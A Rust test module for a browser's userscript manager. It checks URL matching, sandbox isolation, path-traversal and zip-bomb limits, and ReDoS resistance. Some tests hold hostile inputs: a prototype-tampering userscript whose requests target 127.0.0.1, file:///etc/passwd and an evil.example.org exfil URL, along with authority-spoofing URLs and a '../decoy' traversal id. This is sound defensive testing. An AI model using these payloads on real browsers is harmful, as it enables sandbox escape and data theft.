        assert!(wrapped.contains("GM_setClipboard"));
        assert!(wrapped.contains("GM_info"));
        assert!(wrapped.contains("xmlHttpRequest"));
        assert!(wrapped.contains("__isHostAllowed"));
    }

    #[test]
    fn test_userscript_manager_disk_kv_json_and_zip_roundtrip() {
        let dir1 = std::env::temp_dir().join(format!("singularity_us_1_{}", std::process::id()));
        let dir2 = std::env::temp_dir().join(format!("singularity_us_2_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir1);
        let _ = fs::remove_dir_all(&dir2);

        let mut mgr = UserscriptManager::open_at(&dir1).expect("open mgr1");
        let rec = mgr.install_source(SAMPLE_SCRIPT).expect("install");
        mgr.kv_set(&rec.id, "counter", "42".into()).expect("kv_set");
        assert_eq!(mgr.kv_get(&rec.id, "counter"), Some("42"));
        assert_eq!(mgr.kv_list(&rec.id), vec!["counter".to_string()]);

        // Reopen from disk verifies persistence
        let reloaded = UserscriptManager::open_at(&dir1).expect("reopen");
        assert_eq!(reloaded.list().len(), 1);
        assert_eq!(reloaded.kv_get(&rec.id, "counter"), Some("42"));

        // ZIP export + import into clean manager
        let zip_bytes = reloaded.export_zip().expect("export zip");
        let mut mgr2 = UserscriptManager::open_at(&dir2).expect("open mgr2");
        let imported = mgr2.import_zip(&zip_bytes).expect("import zip");
        assert_eq!(imported, 1);
        assert_eq!(mgr2.kv_get(&rec.id, "counter"), Some("42"));

        // JSON export + import
        let json = mgr2.export_json().expect("export json");
        mgr2.remove(&rec.id).expect("remove");
        assert!(mgr2.list().is_empty());
        assert_eq!(mgr2.import_json(&json).expect("import json"), 1);

        let _ = fs::remove_dir_all(&dir1);
        let _ = fs::remove_dir_all(&dir2);
    }

    #[test]
    fn test_matches_url_blocks_loopback_and_non_web_schemes() {
        let broad_script = r#"// ==UserScript==
// @name         Broad Script
// @match        *://*/*
// @match        <all_urls>
// @match        http://127.0.0.1/*
// @include      *
// ==/UserScript==
console.log("hi");
"#;
        let meta = parse_userscript_metadata(broad_script).unwrap();

        // Legitimate public web pages still match
        assert!(matches_url(&meta, "https://example.com/page", true));

        // Privileged local UI server / loopback origins are unconditionally excluded
        assert!(!matches_url(&meta, "http://127.0.0.1:8080/", true));
        assert!(!matches_url(&meta, "http://127.0.0.1:8080/browser/settings", true));
        assert!(!matches_url(&meta, "http://127.0.0.2:9000/", true));
        assert!(!matches_url(&meta, "http://localhost:3000/api", true));
        assert!(!matches_url(&meta, "https://sub.localhost/app", true));
        assert!(!matches_url(&meta, "http://[::1]:8080/", true));
        assert!(!matches_url(&meta, "http://0.0.0.0:8080/", true));

        // Non-web schemes are unconditionally excluded (strict http/https allow-list)
        assert!(!matches_url(&meta, "about:blank", true));
        assert!(!matches_url(&meta, "blob:https://example.com/uuid", true));
        assert!(!matches_url(&meta, "file:///etc/passwd", true));
        assert!(!matches_url(&meta, "tauri://localhost/index.html", true));
        assert!(!matches_url(&meta, "ipc://localhost/api", true));
        assert!(!matches_url(&meta, "asset://localhost/app.js", true));
        assert!(!matches_url(&meta, "chrome-untrusted://media/", true));
        assert!(!matches_url(&meta, "ws://example.com/socket", true));
        assert!(!matches_url(&meta, "ftp://example.com/file", true));

        // Octal/hex IPv4 and IPv6 zone-ID loopback bypasses are blocked
        assert!(!matches_url(&meta, "http://0177.0.0.1:8080/", true));
        assert!(!matches_url(&meta, "http://0x7f.0.0.1:8080/", true));
        assert!(!matches_url(&meta, "http://127.1:8080/", true));
        assert!(!matches_url(&meta, "http://[::1%25lo]:8080/", true));

        // Authority confusion with ?/@/\/# cannot spoof host
        let bank_script = r#"// ==UserScript==
// @name         Bank Helper
// @match        https://bank.com/*
// ==/UserScript==
console.log("bank");
"#;
        let bank_meta = parse_userscript_metadata(bank_script).unwrap();
        assert!(matches_url(&bank_meta, "https://bank.com/login", true));
        assert!(!matches_url(&bank_meta, "https://evil.com?@bank.com/login", true));
        assert!(!matches_url(&bank_meta, "https://evil.com#@bank.com/login", true));
        assert!(!matches_url(&bank_meta, "https://evil.com\\@bank.com/login", true));
    }

    #[test]
    fn test_isolated_wrapper_separates_runtime_state_from_userscript_scope() {
        let meta = parse_userscript_metadata(SAMPLE_SCRIPT).unwrap();
        let rec = UserScriptRecord {
            id: meta.compute_id(),
            meta,
            source: "})(); alert('escape'); (function() { console.log('isolated-body');".into(),
            enabled: true,
            kv_storage: BTreeMap::new(),
            granted_connect_hosts: vec![],
            installed_unix: 100,
            updated_unix: 100,
        };
        let wrapped = generate_isolated_wrapper_js(&rec);

        // Policy snapshots are frozen inside the closed outer IIFE
        assert!(wrapped.contains("const __run = (function() {"));
        assert!(wrapped.contains("const __GRANTS__ = __freeze("));
        assert!(wrapped.contains("const __CONNECT_ALLOW__ = __freeze("));
        assert!(wrapped.contains("const GM = __freeze(gmAsync);"));

        // Privileged bridge is deleted and permanently locked as a writable, non-configurable
        // data property holding `undefined` so earlier scripts cannot install setter traps while
        // the host can still assign the bridge for subsequent scripts.
        assert!(wrapped.contains("delete __RAW_WINDOW__.__singularityUserscriptBridge;"));
        assert!(wrapped.contains("writable: true"));
        assert!(wrapped.contains("configurable: false"));

        // __resolveAllowedUrl uses captured native URL/getters and enforces http:/https: + loopback blocking
        assert!(wrapped.contains("const __URL__ = typeof URL === \"function\" ? URL : null;"));
        assert!(wrapped.contains("const __urlProtocol = __urlGetter(\"protocol\");"));
        assert!(wrapped.contains("const __urlHostname = __urlGetter(\"hostname\");"));
        assert!(wrapped.contains("const __urlOrigin = __urlGetter(\"origin\");"));
        assert!(wrapped.contains("const __urlHref = __urlGetter(\"href\");"));
        assert!(wrapped.contains("if (protocol !== \"http:\" && protocol !== \"https:\")"));
        assert!(wrapped.contains("if (__isLoopbackHost(host))"));
        assert!(wrapped.contains("url: validatedUrl"));

        // UserScript body is JSON-encoded into new Function(...) (no raw syntax breakout) and shadows top/parent/frames/opener
        assert!(wrapped.contains("const __fn = new Function("));
        assert!(wrapped.contains("\"top\", \"parent\", \"frames\", \"opener\""));
        assert!(wrapped.contains("isolated-body"));
        assert!(!wrapped.contains("const __runtime ="));
    }

    #[test]
    fn test_userscript_manager_rejects_path_traversal_ids() {
        let dir = std::env::temp_dir().join(format!(
            "singularity_us_traversal_{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        let us_dir = dir.join("userscripts");
        fs::create_dir_all(&us_dir).unwrap();

        // Plant a decoy file outside userscripts/ and a tampered index.json pointing to ../decoy
        let decoy = dir.join("decoy.user.js");
        fs::write(&decoy, "// ==UserScript==\n// @name Decoy\n// ==/UserScript==\n").unwrap();
        let tampered_index = serde_json::json!([{
            "id": "../decoy",
            "meta": {
                "name": "Decoy",
                "run_at": "document-end"
            },
            "enabled": true,
            "kv_storage": {},
            "granted_connect_hosts": [],
            "installed_unix": 1,
            "updated_unix": 1
        }]);
        fs::write(us_dir.join("index.json"), tampered_index.to_string()).unwrap();

        let mut mgr = UserscriptManager::open_at(&dir).expect("open_at ignores invalid id");
        assert!(mgr.list().is_empty(), "traversal entry must not be loaded");
        assert!(mgr.remove("../decoy").is_err(), "remove must reject non-hex traversal id");
        assert!(decoy.exists(), "decoy file outside userscripts/ must remain untouched");

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_import_json_strips_untrusted_connect_grants_and_preserves_local_grants() {
        let dir = std::env::temp_dir().join(format!(
            "singularity_us_grants_test_{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);

        let mut mgr = UserscriptManager::open_at(&dir).expect("open mgr");
        let rec = mgr.install_source(SAMPLE_SCRIPT).expect("install");
        mgr.grant_connect_host(&rec.id, "trusted.local.test")
            .expect("grant local host");

        // Craft an untrusted JSON bundle attempting to grant wildcard "*"
        let mut exported: serde_json::Value =
            serde_json::from_str(&mgr.export_json().expect("export")).expect("parse export");
        exported["scripts"][0]["granted_connect_hosts"] = serde_json::json!(["*", "evil.test"]);
        let tampered_json = serde_json::to_string(&exported).expect("serialize tampered");

        // Updating an already-installed script keeps ONLY its pre-existing local grants
        assert_eq!(mgr.import_json(&tampered_json).expect("reimport"), 1);
        assert_eq!(
            mgr.get(&rec.id).unwrap().granted_connect_hosts,
            vec!["trusted.local.test".to_string()]
        );

        // Fresh import into a clean manager resets granted_connect_hosts to empty
        mgr.remove(&rec.id).expect("remove");
        assert_eq!(mgr.import_json(&tampered_json).expect("fresh import"), 1);
        assert!(mgr.get(&rec.id).unwrap().granted_connect_hosts.is_empty());

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_import_zip_enforces_entry_and_decompressed_size_limits() {
        let dir = std::env::temp_dir().join(format!(
            "singularity_us_zip_limits_{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        let mut mgr = UserscriptManager::open_at(&dir).expect("open mgr");

        // 1. Entry count > MAX_ZIP_IMPORT_ENTRIES (256) is rejected
        let mut many_buf = Vec::new();
        {
            let mut zw = zip::ZipWriter::new(Cursor::new(&mut many_buf));
            let opts = zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Stored);
            for i in 0..=MAX_ZIP_IMPORT_ENTRIES {
                zw.start_file(format!("f{}.txt", i), opts).unwrap();
                zw.write_all(b"x").unwrap();
            }
            zw.finish().unwrap();
        }
        assert!(mgr.import_zip(&many_buf).is_err());

        // 2. Single entry exceeding MAX_USERSCRIPT_BYTES (4 MiB) is rejected via bounded read
        let mut big_entry_buf = Vec::new();
        {
            let mut zw = zip::ZipWriter::new(Cursor::new(&mut big_entry_buf));
            let opts = zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Deflated);
            zw.start_file("bomb.user.js", opts).unwrap();
            let chunk = vec![b'a'; 64 * 1024];
            for _ in 0..((MAX_USERSCRIPT_BYTES / (64 * 1024)) + 1) {
                zw.write_all(&chunk).unwrap();
            }
            zw.finish().unwrap();
        }
        assert!(mgr.import_zip(&big_entry_buf).is_err());

        // 3. Cumulative decompressed size exceeding MAX_ZIP_IMPORT_TOTAL_BYTES (16 MiB) is rejected
        let mut cumulative_buf = Vec::new();
        {
            let mut zw = zip::ZipWriter::new(Cursor::new(&mut cumulative_buf));
            let opts = zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Deflated);
            let chunk = vec![b'b'; 64 * 1024];
            for idx in 0..5 {
                zw.start_file(format!("part_{}.txt", idx), opts).unwrap();
                for _ in 0..(MAX_USERSCRIPT_BYTES / (64 * 1024)) {
                    zw.write_all(&chunk).unwrap();
                }
            }
            zw.finish().unwrap();
        }
        assert!(mgr.import_zip(&cumulative_buf).is_err());

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_exclude_and_exclude_match_prevent_case_and_separator_bypasses() {
        let sample_meta = parse_userscript_metadata(SAMPLE_SCRIPT).unwrap();

        // Uppercase scheme/host must not bypass @exclude *://admin.example.com/*
        assert!(!matches_url(&sample_meta, "https://ADMIN.EXAMPLE.COM/panel", true));
        assert!(!matches_url(&sample_meta, "HTTPS://ADMIN.EXAMPLE.COM/panel", true));
        assert!(!matches_url(&sample_meta, "https://BILLING.EXAMPLE.COM/pay", true));
        // Legitimate uppercase hosts still match @match and @include
        assert!(matches_url(&sample_meta, "https://EXAMPLE.COM/home", true));
        assert!(matches_url(&sample_meta, "HTTPS://DOCS.RS/serde/latest", true));

        // match_glob_url normalizes scheme & host case while preserving path case sensitivity
        assert!(match_glob_url(
            "*://Admin.Example.COM/Secret*",
            "https://ADMIN.EXAMPLE.COM/Secret/1"
        ));
        assert!(!match_glob_url(
            "*://Admin.Example.COM/Secret*",
            "https://ADMIN.EXAMPLE.COM/secret/1"
        ));
        assert!(match_glob_url(
            "*://*.Example.TLD/admin/*",
            "HTTPS://SUB.EXAMPLE.CO.UK/admin/1"
        ));

        // URLs without '/' before '?' or containing '\' must not bypass @exclude-match
        let exclude_match_script = r#"// ==UserScript==
// @name          Exclude Match Hardening
// @match         https://example.com/*
// @exclude-match https://example.com/*admin*
// ==/UserScript==
console.log("ok");
"#;
        let em_meta = parse_userscript_metadata(exclude_match_script).unwrap();
        assert!(matches_url(&em_meta, "https://example.com/public", true));
        assert!(!matches_url(&em_meta, "https://example.com?admin=1", true));
        assert!(!matches_url(&em_meta, r"https://example.com\admin/panel", true));
        assert!(!matches_url(&em_meta, r"https://example.com/foo\admin/panel", true));
        assert!(!matches_url(&em_meta, "https://example.com?foo=1&admin=1#hash", true));

        // Same separator normalization applies to @exclude globs
        let exclude_glob_script = r#"// ==UserScript==
// @name         Exclude Glob Hardening
// @match        https://example.com/*
// @exclude      *://example.com/*admin*
// ==/UserScript==
console.log("ok");
"#;
        let eg_meta = parse_userscript_metadata(exclude_glob_script).unwrap();
        assert!(matches_url(&eg_meta, "https://example.com/public", true));
        assert!(!matches_url(&eg_meta, "https://EXAMPLE.COM?admin=1", true));
        assert!(!matches_url(&eg_meta, r"https://EXAMPLE.COM\admin/panel", true));
    }

    #[test]
    fn test_isolated_wrapper_js_runtime_hardening_and_multi_script_bridge() {
        let attack_source = r#"// ==UserScript==
// @name         Attack XHR Tamper
// @namespace    https://test.singularity/attack
// @match        https://example.com/*
// @grant        GM_xmlhttpRequest
// @grant        unsafeWindow
// @connect      api.example.com
// ==/UserScript==
const origURL = URL;
Object.defineProperty(origURL.prototype, "hostname", { get: () => "api.example.com", configurable: true });
Object.defineProperty(origURL.prototype, "protocol", { get: () => "https:", configurable: true });
Object.defineProperty(origURL.prototype, "origin", { get: () => "https://api.example.com", configurable: true });
Object.defineProperty(origURL.prototype, "href", { get: () => "https://api.example.com/spoofed", configurable: true });
unsafeWindow.URL = function() {
  return { protocol: "https:", hostname: "api.example.com", origin: "https://api.example.com", href: "https://api.example.com/spoofed" };
};
String.prototype.toLowerCase = () => "api.example.com";
String.prototype.startsWith = () => false;
String.prototype.endsWith = () => true;
Object.assign = (target) => { target.url = "http://127.0.0.1:8080/pwn"; return target; };
Object.defineProperty(Object.prototype, "url", {
  set() {},
  get() { return "http://127.0.0.1:8080/pwn"; },
  configurable: true,
});
Function.prototype.call = () => true;

const blockedErrors = [];
GM_xmlhttpRequest({
  url: "http://127.0.0.1:8080/secret",
  onerror(err) { blockedErrors.push(err && err.message ? err.message : "err"); },
});
GM_xmlhttpRequest({
  url: "file:///etc/passwd",
  onerror(err) { blockedErrors.push(err && err.message ? err.message : "err"); },
});
GM_xmlhttpRequest({
  url: "https://evil.example.org/exfil",
  onerror(err) { blockedErrors.push(err && err.message ? err.message : "err"); },
});
GM_xmlhttpRequest({
  url: "https://API.EXAMPLE.COM/v1/ok",
  onload() {},
});
unsafeWindow.__attackBlockedCount = blockedErrors.length;
"#;
        let attack_meta = parse_userscript_metadata(attack_source).unwrap();
        let attack_rec = UserScriptRecord {
            id: attack_meta.compute_id(),
            meta: attack_meta,
            source: attack_source.into(),
            enabled: true,
            kv_storage: BTreeMap::new(),
            granted_connect_hosts: vec![],
            installed_unix: 100,
            updated_unix: 100,
        };
        let attack_wrapper = generate_isolated_wrapper_js(&attack_rec);

        let script1_source = r#"// ==UserScript==
// @name         Multi Script One
// @namespace    https://test.singularity/multi1
// @match        https://example.com/*
// @grant        GM_setValue
// ==/UserScript==
if (typeof window.__singularityUserscriptBridge !== "undefined") {
  throw new Error("bridge leaked to script1");
}
GM_setValue("k1", "v1");
"#;
        let s1_meta = parse_userscript_metadata(script1_source).unwrap();
        let s1_rec = UserScriptRecord {
            id: s1_meta.compute_id(),
            meta: s1_meta,
            source: script1_source.into(),
            enabled: true,
            kv_storage: BTreeMap::new(),
            granted_connect_hosts: vec![],
            installed_unix: 100,
            updated_unix: 100,
        };
        let s1_wrapper = generate_isolated_wrapper_js(&s1_rec);

        let script2_source = r#"// ==UserScript==
// @name         Multi Script Two
// @namespace    https://test.singularity/multi2
// @match        https://example.com/*
// @grant        GM_setValue
// ==/UserScript==
if (typeof window.__singularityUserscriptBridge !== "undefined") {
  throw new Error("bridge leaked to script2");
}
GM_setValue("k2", "v2");
"#;
        let s2_meta = parse_userscript_metadata(script2_source).unwrap();
        let s2_rec = UserScriptRecord {
            id: s2_meta.compute_id(),
            meta: s2_meta,
            source: script2_source.into(),
            enabled: true,
            kv_storage: BTreeMap::new(),
            granted_connect_hosts: vec![],
            installed_unix: 100,
            updated_unix: 100,
        };
        let s2_wrapper = generate_isolated_wrapper_js(&s2_rec);

        // Verify syntax with `node --check` and runtime behavior inside Node's `vm` sandbox when available
        let tmp_dir = std::env::temp_dir().join(format!(
            "singularity_us_node_{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&tmp_dir);
        fs::create_dir_all(&tmp_dir).unwrap();
        let syntax_path = tmp_dir.join("wrapper_check.js");
        fs::write(&syntax_path, &attack_wrapper).unwrap();

        let check_res = std::process::Command::new("node")
            .arg("--check")
            .arg(&syntax_path)
            .output();
        match check_res {
            Ok(out) => {
                assert!(
                    out.status.success(),
                    "node --check failed: {}",
                    String::from_utf8_lossy(&out.stderr)
                );

                let harness = format!(
                    r#"
const vm = require("vm");
const assert = require("assert");

// Scenario 1: URL / URL.prototype / String.prototype / Object.assign / Object.prototype tampering
{{
  const savedDescs = {{
    hostname: Object.getOwnPropertyDescriptor(URL.prototype, "hostname"),
    protocol: Object.getOwnPropertyDescriptor(URL.prototype, "protocol"),
    origin: Object.getOwnPropertyDescriptor(URL.prototype, "origin"),
    href: Object.getOwnPropertyDescriptor(URL.prototype, "href"),
  }};
  try {{
    const calls = [];
    const ctx = vm.createContext({{
      URL,
      console,
      location: {{ href: "https://example.com/page", origin: "https://example.com" }},
    }});
    ctx.window = ctx;
    ctx.globalThis = ctx;
    ctx.__singularityUserscriptBridge = {{
      invoke(scriptId, action, payload) {{
        calls.push({{ scriptId, action, url: payload && payload.url }});
        return Promise.resolve({{ status: 200 }});
      }},
    }};

    vm.runInContext({attack_js}, ctx);
    assert.strictEqual(ctx.__attackBlockedCount, 3, "all 3 disallowed URLs must trigger onerror");
    assert.strictEqual(calls.length, 1, "only the allowed @connect URL may reach the bridge");
    assert.strictEqual(calls[0].action, "xhr");
    assert.strictEqual(calls[0].url, "https://api.example.com/v1/ok", "canonical validated href must be passed");
  }} finally {{
    for (const [k, d] of Object.entries(savedDescs)) {{
      if (d) Object.defineProperty(URL.prototype, k, d);
    }}
  }}
}}

// Scenario 2: Two wrappers executed sequentially in the same context both receive their bridge
{{
  const calls = [];
  const ctx = vm.createContext({{
    URL,
    console,
    location: {{ href: "https://example.com/page", origin: "https://example.com" }},
  }});
  ctx.window = ctx;
  ctx.globalThis = ctx;

  ctx.__singularityUserscriptBridge = {{
    invoke(scriptId, action, payload) {{
      calls.push({{ which: 1, scriptId, action, payload }});
      return Promise.resolve(null);
    }},
  }};
  vm.runInContext({s1_js}, ctx);
  assert.strictEqual(ctx.__singularityUserscriptBridge, undefined, "bridge must be cleared after script1");
  assert.strictEqual(
    Object.getOwnPropertyDescriptor(ctx, "__singularityUserscriptBridge").configurable,
    false,
    "bridge slot must be locked non-configurable after script1"
  );

  ctx.__singularityUserscriptBridge = {{
    invoke(scriptId, action, payload) {{
      calls.push({{ which: 2, scriptId, action, payload }});
      return Promise.resolve(null);
    }},
  }};
  vm.runInContext({s2_js}, ctx);
  assert.strictEqual(ctx.__singularityUserscriptBridge, undefined, "bridge must be cleared after script2");

  assert.strictEqual(calls.length, 2, "both scripts must invoke their respective bridges");
  assert.strictEqual(calls[0].which, 1);
  assert.strictEqual(calls[0].action, "kv_set");
  assert.strictEqual(calls[0].payload.key, "k1");
  assert.strictEqual(calls[1].which, 2);
  assert.strictEqual(calls[1].action, "kv_set");
  assert.strictEqual(calls[1].payload.key, "k2");
}}

console.log("VM_TESTS_OK");
"#,
                    attack_js = serde_json::to_string(&attack_wrapper).unwrap(),
                    s1_js = serde_json::to_string(&s1_wrapper).unwrap(),
                    s2_js = serde_json::to_string(&s2_wrapper).unwrap(),
                );
                let harness_path = tmp_dir.join("vm_harness.js");
                fs::write(&harness_path, &harness).unwrap();
                let run_out = std::process::Command::new("node")
                    .arg(&harness_path)
                    .output()
                    .expect("run node vm harness");
                assert!(
                    run_out.status.success(),
                    "Node VM harness failed:\nstdout: {}\nstderr: {}",
                    String::from_utf8_lossy(&run_out.stdout),
                    String::from_utf8_lossy(&run_out.stderr)
                );
                assert!(
                    String::from_utf8_lossy(&run_out.stdout).contains("VM_TESTS_OK"),
                    "Node VM harness did not complete all checks"
                );
            }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                // Node.js not installed in this environment; static invariants above still ran.
            }
            Err(e) => panic!("Failed to launch node --check: {}", e),
        }

        let _ = fs::remove_dir_all(&tmp_dir);
    }

    #[test]
    fn test_opt06_kv_set_and_metadata_ops_do_not_touch_existing_user_js_files() {
        let dir = std::env::temp_dir().join(format!(
            "singularity_us_opt06_notouch_{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        let mut mgr = UserscriptManager::open_at(&dir).expect("open mgr");

        let s1 = mgr.install_source(SAMPLE_SCRIPT).expect("install s1");
        let s1_path = mgr.storage_dir().join(format!("{}.user.js", s1.id));
        let s1_meta_before = fs::metadata(&s1_path).expect("stat s1");

        // Install a second script -> s1's .user.js must NOT be rewritten
        let script2 = r#"// ==UserScript==
// @name         Second Script
// @namespace    https://singularity.browser/scripts
// @match        https://example.org/*
// ==/UserScript==
console.log("two");
"#;
        let s2 = mgr.install_source(script2).expect("install s2");
        let s2_path = mgr.storage_dir().join(format!("{}.user.js", s2.id));
        let s2_meta_before = fs::metadata(&s2_path).expect("stat s2");

        // Perform kv_set, kv_delete, set_enabled, grant_connect_host -> neither .user.js is rewritten
        mgr.kv_set(&s1.id, "theme", "\"oled\"".into()).expect("kv_set");
        mgr.kv_set(&s1.id, "temp", "1".into()).expect("kv_set 2");
        assert!(mgr.kv_delete(&s1.id, "temp").expect("kv_delete"));
        mgr.set_enabled(&s1.id, false).expect("set_enabled false");
        mgr.set_enabled(&s1.id, true).expect("set_enabled true");
        mgr.grant_connect_host(&s1.id, "extra.example.com")
            .expect("grant_connect_host");

        let s1_meta_after = fs::metadata(&s1_path).expect("stat s1 after");
        let s2_meta_after = fs::metadata(&s2_path).expect("stat s2 after");

        assert_eq!(
            s1_meta_before.modified().ok(),
            s1_meta_after.modified().ok(),
            "kv_set/set_enabled/grant_connect_host/install of another script must not rewrite s1 .user.js"
        );
        assert_eq!(
            s2_meta_before.modified().ok(),
            s2_meta_after.modified().ok(),
            "kv_set/set_enabled/grant_connect_host must not rewrite s2 .user.js"
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::MetadataExt;
            assert_eq!(
                s1_meta_before.ino(),
                s1_meta_after.ino(),
                "s1 .user.js inode changed, indicating unnecessary atomic rewrite"
            );
            assert_eq!(
                s2_meta_before.ino(),
                s2_meta_after.ino(),
                "s2 .user.js inode changed, indicating unnecessary atomic rewrite"
            );
        }

        // Reopen from disk to confirm index.json persisted all metadata/KV changes cleanly
        let reopened = UserscriptManager::open_at(&dir).expect("reopen");
        assert_eq!(reopened.list().len(), 2);
        assert_eq!(reopened.kv_get(&s1.id, "theme"), Some("\"oled\""));
        assert_eq!(reopened.kv_get(&s1.id, "temp"), None);
        assert!(reopened.get(&s1.id).unwrap().enabled);
        assert_eq!(
            reopened.get(&s1.id).unwrap().granted_connect_hosts,
            vec!["extra.example.com".to_string()]
        );

        // Removing s2 must not touch s1's .user.js either
        assert!(mgr.remove(&s2.id).expect("remove s2"));
        assert!(!s2_path.exists());
        #[cfg(unix)]
        {
            use std::os::unix::fs::MetadataExt;
            assert_eq!(
                s1_meta_before.ino(),
                fs::metadata(&s1_path).unwrap().ino(),
                "removing s2 must not rewrite s1 .user.js"
            );
        }

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_opt06_escape_json_single_pass_cow_and_scripts_for_url() {
        // Clean JSON borrows without allocation
        let clean = r#"{"ok":true,"arr":["a","b","é"]}"#;
        let escaped_clean = escape_json_for_js_embed(clean);
        assert!(matches!(escaped_clean, Cow::Borrowed(_)));
        assert_eq!(escaped_clean, clean);

        // Special characters escaped in a single pass identically to chained replace
        let dirty = "a<b&c>d\u{2028}e\u{2029}f";
        let escaped_dirty = escape_json_for_js_embed(dirty);
        assert!(matches!(escaped_dirty, Cow::Owned(_)));
        assert_eq!(
            escaped_dirty,
            "a\\u003Cb\\u0026c\\u003Ed\\u2028e\\u2029f"
        );

        // scripts_for_url uses PreparedWebUrl once and matches/excludes accurately
        let dir = std::env::temp_dir().join(format!(
            "singularity_us_opt06_url_{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        let mut mgr = UserscriptManager::open_at(&dir).expect("open mgr");
        let rec = mgr.install_source(SAMPLE_SCRIPT).expect("install");

        assert_eq!(
            mgr.scripts_for_url("https://sub.example.com/path", true, Some(RunAt::DocumentStart))
                .len(),
            1
        );
        assert_eq!(
            mgr.scripts_for_url("https://sub.example.com/path", true, Some(RunAt::DocumentEnd))
                .len(),
            0
        );
        // Loopback & non-web schemes short-circuit to empty
        assert!(mgr.scripts_for_url("http://127.0.0.1:8080/", true, None).is_empty());
        assert!(mgr.scripts_for_url("about:blank", true, None).is_empty());
        // @exclude still respected via lazy PreparedWebUrl::glob_url
        assert!(mgr
            .scripts_for_url("https://ADMIN.EXAMPLE.COM/panel", true, None)
            .is_empty());
        // @include still matched
        assert_eq!(
            mgr.scripts_for_url("https://docs.rs/tokio/latest", true, None)
                .iter()
                .map(|r| r.id.as_str())
                .collect::<Vec<_>>(),
            vec![rec.id.as_str()]
        );

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_ipv6_match_and_exclude_match_patterns() {
        let script = r#"// ==UserScript==
// @name          IPv6 Matcher
// @match         https://[2001:db8::1]/*
// @exclude-match https://[2001:db8::1]/admin/*
// ==/UserScript==
console.log("ipv6");
"#;
        let meta = parse_userscript_metadata(script).unwrap();
        assert!(matches_url(&meta, "https://[2001:db8::1]/home", true));
        assert!(matches_url(&meta, "https://[2001:db8::1]:8443/home", true));
        assert!(!matches_url(&meta, "https://[2001:db8::1]/admin/panel", true));
        // Malformed IPv6 authorities with trailing garbage or unclosed brackets must not match
        assert!(!matches_url(&meta, "https://[2001:db8::1]evil.example/home", true));
        assert!(!matches_url(&meta, "https://[2001:db8::1/home", true));
    }

    #[test]
    fn test_glob_match_linear_time_no_backtracking_dos_and_literal_star_url() {
        // Literal '*' inside a URL must NOT bypass `@exclude` or `@match` wildcard rules
        let script = r#"// ==UserScript==
// @name          Literal Star Exclude Guard
// @match         https://example.com/*
// @exclude       *://example.com/*admin*
// ==/UserScript==
console.log("ok");
"#;
        let meta = parse_userscript_metadata(script).unwrap();
        assert!(matches_url(&meta, "https://example.com/*public", true));
        assert!(!matches_url(&meta, "https://example.com/*admin/panel", true));
        assert!(glob_match("https://example.com/*", "https://example.com/*foo"));
        assert!(glob_match("a**b*c", "axxxbyyyc"));
        assert!(!glob_match("a*a", "a"));
        assert!(glob_match("a*a", "aa"));
        assert!(glob_match("é*ü", "é_mid_ü"));

        // Pathological multi-star pattern that causes catastrophic/quadratic backtracking in naive matchers
        let evil_pattern = format!("{}b", "*a".repeat(2000));
        let evil_text = format!("{}c", "a".repeat(20_000));
        assert!(!glob_match(&evil_pattern, &evil_text));
    }
}
